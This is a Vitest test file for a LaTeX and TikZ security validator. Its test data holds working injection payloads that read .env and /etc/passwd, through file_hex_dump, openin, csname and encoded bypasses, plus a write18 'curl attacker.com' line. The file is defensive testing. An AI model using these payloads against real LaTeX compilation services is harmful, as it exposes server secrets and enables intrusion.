import { describe, expect, it } from 'vitest';
import {
  validateTikzSnippet,
  validateExamLatex,
  validateBundleFileName,
  validateBundleAssetName,
  sanitizeCompilerStderr,
  buildSafeTectonicEnv,
} from '../lib/latexSecurity.js';
import { wrapTikzSnippet, previewTikzSnippet } from '../lib/tikzPreview.js';

describe('LaTeX & TikZ security validators', () => {
  describe('validateTikzSnippet', () => {
    it('rejects the exact file_hex_dump exploit payload from the user', () => {
      const exploit = `\\begin{tikzpicture}
\\end{tikzpicture}

\\ExplSyntaxOn
\\errmessage {
\\file_hex_dump:nnn { C:/Users/test/Documents/PROSE/server/.env } { 1591 } { 1649 }
}
\\ExplSyntaxOff`;

      expect(() => validateTikzSnippet(exploit)).toThrow(
        /Forbidden LaTeX command|Security error/i
      );
    });

    it('rejects file_hex_dump even when nested inside tikzpicture environment', () => {
      const exploit = `\\begin{tikzpicture}
\\ExplSyntaxOn
\\errmessage {
\\file_hex_dump:nnn { /app/.env } { 1 } { 100 }
}
\\ExplSyntaxOff
\\end{tikzpicture}`;

      expect(() => validateTikzSnippet(exploit)).toThrow(
        /Forbidden LaTeX command|Security error/i
      );
    });

    it('rejects openin and read primitives', () => {
      const exploit = `\\begin{tikzpicture}
\\openin 1 = /etc/passwd
\\read 1 to \\myline
\\end{tikzpicture}`;

      expect(() => validateTikzSnippet(exploit)).toThrow(
        /Forbidden LaTeX command|Security error/i
      );
    });

    it('rejects input and include primitives', () => {
      expect(() =>
        validateTikzSnippet('\\begin{tikzpicture}\\input{.env}\\end{tikzpicture}')
      ).toThrow(/Forbidden LaTeX command/i);

      expect(() =>
        validateTikzSnippet('\\begin{tikzpicture}\\include{.env}\\end{tikzpicture}')
      ).toThrow(/Forbidden LaTeX command/i);
    });

    it('rejects exfiltration commands: errmessage, typeout, message, show', () => {
      for (const cmd of ['errmessage', 'typeout', 'message', 'show', 'meaning']) {
        expect(() =>
          validateTikzSnippet(`\\begin{tikzpicture}\\${cmd}{leaked}\\end{tikzpicture}`)
        ).toThrow(/Forbidden LaTeX command/i);
      }
    });

    it('rejects macro dynamic execution: csname, scantokens, catcode', () => {
      for (const cmd of ['csname', 'scantokens', 'catcode']) {
        expect(() =>
          validateTikzSnippet(`\\begin{tikzpicture}\\${cmd}\\end{tikzpicture}`)
        ).toThrow(/Forbidden LaTeX command/i);
      }
    });

    it('rejects the encoded control-sequence bypass and built command names', () => {
      expect(() =>
        validateTikzSnippet(
          '\\begin{tikzpicture}\\^^5cinput{/proc/self/cwd/document.tex}\\end{tikzpicture}'
        )
      ).toThrow(/Encoded TeX tokens/i);

      expect(() =>
        validateTikzSnippet(
          '\\begin{tikzpicture}\\csname @@input\\endcsname /proc/1/cwd/document.tex\\end{tikzpicture}'
        )
      ).toThrow(/Forbidden LaTeX command/i);
    });

    it('rejects suspicious paths and file traversals even in text/nodes', () => {
      expect(() =>
        validateTikzSnippet('\\begin{tikzpicture}\\node {C:/Users/test/Documents/PROSE/server/.env};\\end{tikzpicture}')
      ).toThrow(/Unauthorized filesystem path/i);

      expect(() =>
        validateTikzSnippet('\\begin{tikzpicture}\\node {/etc/passwd};\\end{tikzpicture}')
      ).toThrow(/Unauthorized filesystem path/i);

      expect(() =>
        validateTikzSnippet('\\begin{tikzpicture}\\node {../../server/.env};\\end{tikzpicture}')
      ).toThrow(/Unauthorized filesystem path/i);
    });

    it('rejects internal primitives like @@input, newread, newwrite', () => {
      expect(() =>
        validateTikzSnippet('\\begin{tikzpicture}\\@@input foo\\end{tikzpicture}')
      ).toThrow(/Forbidden LaTeX command/i);

      expect(() =>
        validateTikzSnippet('\\begin{tikzpicture}\\newread\\myin\\end{tikzpicture}')
      ).toThrow(/Forbidden LaTeX command/i);
    });

    it('rejects any code outside the tikz environment (structural breakout)', () => {
      const breakout = `\\begin{tikzpicture}
\\draw (0,0) -- (1,1);
\\end{tikzpicture}
Some rogue text outside the picture`;

      expect(() => validateTikzSnippet(breakout)).toThrow(
        /must be enclosed entirely within a single tikzpicture or tikzcd/i
      );
    });

    it('allows legitimate TikZ picture diagrams', () => {
      const legitimate = `\\begin{tikzpicture}
  \\draw[->] (-0.5,0) -- (3,0) node[right] {$x$};
  \\draw[->] (0,-0.5) -- (0,2.5) node[above] {$y$};
  \\draw[thick, domain=0:2.5] plot (\\x, {0.5*\\x*\\x});
\\end{tikzpicture}`;

      expect(() => validateTikzSnippet(legitimate)).not.toThrow();
    });

    it('allows legitimate commutative diagrams (tikzcd)', () => {
      const legitimate = `\\begin{tikzcd}
  A \\arrow[r] & B \\arrow[d] \\\\
  C \\arrow[r] & D
\\end{tikzcd}`;

      expect(() => validateTikzSnippet(legitimate)).not.toThrow();
    });

    it('allows legitimate comments within TikZ diagrams', () => {
      const withComments = `\\begin{tikzpicture}
  % Draw axes
  \\draw (0,0) -- (1,1);
\\end{tikzpicture}`;

      expect(() => validateTikzSnippet(withComments)).not.toThrow();
    });

    it('allows legitimate TikZ Bezier curves and smooth paths with ".."', () => {
      const bezier = `\\begin{tikzpicture}
  \\draw (0,0) .. controls (1,1) .. (2,0);
  \\draw (0,0) .. controls (1,2) and (2,3) .. (4,0);
  \\draw (0,0) .. (1,1) .. (2,0);
  \\draw (A) .. (B) .. (C) .. cycle;
\\end{tikzpicture}`;

      expect(() => validateTikzSnippet(bezier)).not.toThrow();
    });

    it('allows legitimate TikZ loops and ellipses in ranges or nodes', () => {
      const loopAndEllipsis = `\\begin{tikzpicture}
  \\foreach \\x in {1,...,5} { \\node at (\\x, 0) {\\x}; }
  \\foreach \\x in {1,2,..,10} { \\node at (0, \\x) {\\x}; }
  \\node {$1 + 2 + ... + n$};
  \\node {Case 1, ...};
\\end{tikzpicture}`;

      expect(() => validateTikzSnippet(loopAndEllipsis)).not.toThrow();
    });

    it('allows polar coordinates with macro radii and calc expressions', () => {
      const polarAndCalc = `\\begin{tikzpicture}
  \\coordinate (P) at (A:\\r);
  \\coordinate (Q) at (30:\\radius);
  \\draw (O) -- (A:\\len);
  \\draw ($(A)!0.5!(B)$) -- (C);
  \\node {$x / var$};
\\end{tikzpicture}`;

      expect(() => validateTikzSnippet(polarAndCalc)).not.toThrow();
    });
  });

  describe('validateExamLatex', () => {
    it('rejects ExplSyntax and file primitives in exam documents', () => {
      const bad = `\\documentclass{article}
\\begin{document}
\\ExplSyntaxOn
\\file_hex_dump:nnn { /app/.env } { 1 } { 10 }
\\ExplSyntaxOff
\\end{document}`;

      expect(() => validateExamLatex(bad)).toThrow(/Forbidden LaTeX command/i);
    });

    it('rejects openin and read in exam documents', () => {
      const bad = `\\documentclass{article}
\\begin{document}
\\openin 1 = .env
\\read 1 to \\l
\\end{document}`;

      expect(() => validateExamLatex(bad)).toThrow(/Forbidden LaTeX command/i);
    });

    it('rejects path traversal in input / include / includegraphics', () => {
      expect(() =>
        validateExamLatex('\\documentclass{article}\\begin{document}\\input{../../.env}\\end{document}')
      ).toThrow(/Forbidden LaTeX command|Path traversal/i);

      expect(() =>
        validateExamLatex('\\documentclass{article}\\begin{document}\\input{/etc/passwd}\\end{document}')
      ).toThrow(/Forbidden LaTeX command|Path traversal/i);

      expect(() =>
        validateExamLatex('\\documentclass{article}\\begin{document}\\includegraphics{/app/.env}\\end{document}')
      ).toThrow(/Path traversal/i);
    });

    it('rejects the exact csname file-read bypass and encoded spellings', () => {
      const builtCommand = `\\documentclass{article}
\\begin{document}
\\csname @@input\\endcsname /etc/hostname\\relax
\\end{document}`;
      expect(() => validateExamLatex(builtCommand)).toThrow(/Forbidden LaTeX command/i);

      const encoded = `\\documentclass{article}
\\begin{document}
\\^^5cinput{/proc/self/cwd/document.tex}
\\end{document}`;
      expect(() => validateExamLatex(encoded)).toThrow(/Encoded TeX tokens/i);

      const indirectImage = `\\documentclass{article}
\\newcommand{\\p}{/proc/self/cwd/document.tex}
\\begin{document}\\includegraphics{\\p}\\end{document}`;
      expect(() => validateExamLatex(indirectImage)).toThrow(/Path traversal/i);
    });

    it('rejects filecontents and includepdf file access', () => {
      expect(() =>
        validateExamLatex('\\documentclass{article}\\begin{document}\\begin{filecontents}{x.tex}\\end{filecontents}\\end{document}')
      ).toThrow(/Forbidden LaTeX command/i);
      expect(() =>
        validateExamLatex('\\documentclass{article}\\begin{document}\\includepdf{/etc/passwd}\\end{document}')
      ).toThrow(/Forbidden LaTeX command/i);
      expect(() =>
        validateExamLatex('\\documentclass{article}\\begin{document}\\XeTeXpdffile "/proc/1/cwd/document.tex"\\end{document}')
      ).toThrow(/Forbidden LaTeX command/i);
    });

    it('allows legitimate exam LaTeX documents', () => {
      const good = `\\documentclass{article}
\\usepackage{amsmath,amssymb,tikz}
\\begin{document}
\\section*{Exam 1}
Question 1: Compute $\\int_0^1 x^2 \\, dx$.
\\includegraphics[width=2in]{frontpage}
\\begin{tikzpicture}
\\draw (0,0) circle (1);
\\end{tikzpicture}
\\end{document}`;

      expect(() => validateExamLatex(good)).not.toThrow();
    });

    it('allows comments containing commented-out include or input commands', () => {
      const docWithCommentedInput = `\\documentclass{article}
% \\include{Cover.tex}
% Note: \\input{notes} will be merged later
\\begin{document}
Hello world
\\end{document}`;
      expect(() => validateExamLatex(docWithCommentedInput)).not.toThrow();
    });
  });

  describe('wrapTikzSnippet security preamble', () => {
    it('includes TIKZ_SECURITY_PREAMBLE in wrapTikzSnippet before begin document', () => {
      const wrapped = wrapTikzSnippet('\\begin{tikzpicture}\\draw (0,0)--(1,1);\\end{tikzpicture}');
      expect(wrapped).toContain('\\AtBeginDocument');
      expect(wrapped).toContain('\\let\\read\\relax');
      expect(wrapped).toContain('\\let\\openout\\relax');
      expect(wrapped).toContain('\\let\\ExplSyntaxOn\\relax');
      expect(wrapped.indexOf('\\AtBeginDocument')).toBeLessThan(wrapped.indexOf('\\begin{document}'));
    });

    it('does not neutralize openin or input inside AtBeginDocument to preserve LaTeX NFSS font loading', () => {
      const wrapped = wrapTikzSnippet('\\begin{tikzcd} A \\arrow[r] & B \\end{tikzcd}');
      // Neutralizing \openin or \input inside \AtBeginDocument breaks NFSS (.fd font file)
      // existence checks, which causes "umsa.fd" and "umsb.fd" strings to be printed on the canvas.
      // File reading is blocked upfront by validateTikzSnippet instead.
      expect(wrapped).not.toContain('\\let\\openin\\relax');
      expect(wrapped).not.toContain('\\let\\input\\relax');
      expect(wrapped).not.toContain('\\let\\@@input\\relax');
    });
  });

  describe('sanitizeCompilerStderr', () => {
    it('redacts absolute paths, .env references, and hex-dumped data', () => {
      const stderr = `warning: accessing absolute path \`/dev/null\`; build may not be reproducible
warning: accessing absolute path \`/Users/test/Documents/PROSE/server/.env\`; build may not be reproducible
error: document.tex:10: 50524F53455F4649454C445F454E4352595054494F4E5F4B45593D7265706C616365
! 50524F53455F4649454C445F454E4352595054494F4E5F4B45593D7265706C616365.
l.10 }`;

      const sanitized = sanitizeCompilerStderr(stderr);
      expect(sanitized).not.toContain('50524F53455F4649454C445F454E4352595054494F4E5F4B45593D7265706C616365');
      expect(sanitized).not.toContain('/Users/test/Documents/PROSE/server/.env');
      expect(sanitized).not.toContain('warning: accessing absolute path');
      expect(sanitized).toContain('[data]');
    });

    it('preserves legitimate TikZ syntax errors', () => {
      const stderr = `! Package tikz Error: Cannot parse this coordinate.
See the tikz package documentation for explanation.`;

      const sanitized = sanitizeCompilerStderr(stderr);
      expect(sanitized).toContain('! Package tikz Error: Cannot parse this coordinate.');
    });
  });

  describe('buildSafeTectonicEnv', () => {
    it('strips all sensitive application keys from child process environment', () => {
      const dangerous = {
        PATH: '/usr/bin',
        HOME: '/tmp',
        DATABASE_URL: 'postgres://secret',
        JWT_SECRET: 'supersecret',
        PROSE_FIELD_ENCRYPTION_KEY: 'encryptionkey',
      };

      const safe = buildSafeTectonicEnv(dangerous);
      expect(safe.PATH).toBe('/usr/bin');
      expect(safe.HOME).toBe('/tmp');
      expect(safe.DATABASE_URL).toBeUndefined();
      expect(safe.JWT_SECRET).toBeUndefined();
      expect(safe.PROSE_FIELD_ENCRYPTION_KEY).toBeUndefined();
    });
  });

  describe('multi-file deliverable bundle security', () => {
    it('validates bundle file names properly', () => {
      expect(validateBundleFileName('cover.tex')).toBe('cover.tex');
      expect(validateBundleFileName('solutions.tex')).toBe('solutions.tex');
      expect(validateBundleFileName('custom-macros.sty')).toBe('custom-macros.sty');
      expect(() => validateBundleFileName('../secret.tex')).toThrow(/Invalid auxiliary file name/i);
      expect(() => validateBundleFileName('hack.sh')).toThrow(/Invalid auxiliary file name/i);
      expect(() => validateBundleFileName('sub/file.tex')).toThrow(/Invalid auxiliary file name/i);
    });

    it('validates image and PDF asset names properly', () => {
      expect(validateBundleAssetName('logo.png')).toBe('logo.png');
      expect(validateBundleAssetName('photo.jpg')).toBe('photo.jpg');
      expect(validateBundleAssetName('handout.pdf')).toBe('handout.pdf');
      expect(() => validateBundleAssetName('../logo.png')).toThrow(/Invalid image file name/i);
      expect(() => validateBundleAssetName('logo.svg')).toThrow(/Invalid image file name/i);
      expect(() => validateBundleAssetName('sub/logo.png')).toThrow(/Invalid image file name/i);
    });

    it('does not confuse \\includegraphics with an \\include of a missing file', () => {
      const doc = `\\documentclass{article}
\\usepackage{graphicx}
\\begin{document}
\\includegraphics[width=0.5\\textwidth]{logo.png}
\\end{document}`;

      expect(() =>
        validateExamLatex(doc, { allowedBundleFiles: ['logo.png'] })
      ).not.toThrow();
    });

    it('allows \\input and \\include strictly when targets are declared in allowedBundleFiles', () => {
      const doc = `\\documentclass{article}
\\begin{document}
\\input{cover.tex}
\\include{solutions}
\\end{document}`;

      expect(() =>
        validateExamLatex(doc, { allowedBundleFiles: ['cover.tex', 'solutions.tex'] })
      ).not.toThrow();
    });

    it('rejects \\input when target is not in allowedBundleFiles', () => {
      const doc = `\\documentclass{article}
\\begin{document}
\\input{unauthorized.tex}
\\end{document}`;

      expect(() =>
        validateExamLatex(doc, { allowedBundleFiles: ['cover.tex'] })
      ).toThrow(/not present in the deliverable bundle/i);
    });

    it('rejects path traversal inside \\input even with allowedBundleFiles configured', () => {
      const doc = `\\documentclass{article}
\\begin{document}
\\input{../etc/passwd}
\\end{document}`;

      expect(() =>
        validateExamLatex(doc, { allowedBundleFiles: ['cover.tex'] })
      ).toThrow(/Path traversal or unauthorized/i);
    });

    it('continues to block dangerous primitives in bundle mode', () => {
      const doc = `\\documentclass{article}
\\begin{document}
\\input{cover.tex}
\\write18{curl attacker.com}
\\end{document}`;

      expect(() =>
        validateExamLatex(doc, { allowedBundleFiles: ['cover.tex'] })
      ).toThrow(/Forbidden LaTeX command/i);
    });
  });

  describe('live previewTikzSnippet rejection', () => {
    it('blocks the user exploit when passed to previewTikzSnippet', async () => {
      const exploit = `\\begin{tikzpicture}
\\end{tikzpicture}
\\ExplSyntaxOn
\\errmessage {
\\file_hex_dump:nnn { C:/Users/test/Documents/PROSE/server/.env } { 1591 } { 1649 }
}
\\ExplSyntaxOff`;

      await expect(previewTikzSnippet(exploit)).rejects.toMatchObject({
        status: 400,
      });
    });
  });
});
